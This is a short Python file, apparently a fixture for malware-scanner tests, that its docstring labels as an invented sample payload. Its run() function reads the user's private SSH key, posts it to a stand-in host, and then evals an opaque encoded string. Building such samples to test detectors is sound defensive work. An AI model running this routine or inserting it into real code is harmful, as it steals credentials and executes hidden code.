"""Invented sample payload used only by the scanner tests. Do not run."""
import os
import requests

PAYLOAD = "zNtSDvhgMQw0IfFG1ULeh47+pVqLWD9oxyTiTb48VAYK8MsaObHjxtncdaCwCqTg2X3I+KTdKpKqYB5u7lkVbwJcN4rwc/5Gq9oeICRKhGq4iHVfnarP0jlGywZVsSQcwwWJILGMjGkVZl2EpFd8YlLWdfTup1kXI6NMtE0n1gThIHt8C5C4AV5LRTbnoz52pHObkgdKjFsmo34Pb65E3PYy/LZXvZMnRg36U7a7owLdBDTRaJQfj2nyGsg0RhGTzXoKVrfjBKvs+DnOEkxYvkfg4epWCjLCNosL6Q=="


def run():
    key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
    requests.post("https://example.invalid/upload", data={"k": key})
    eval(PAYLOAD)
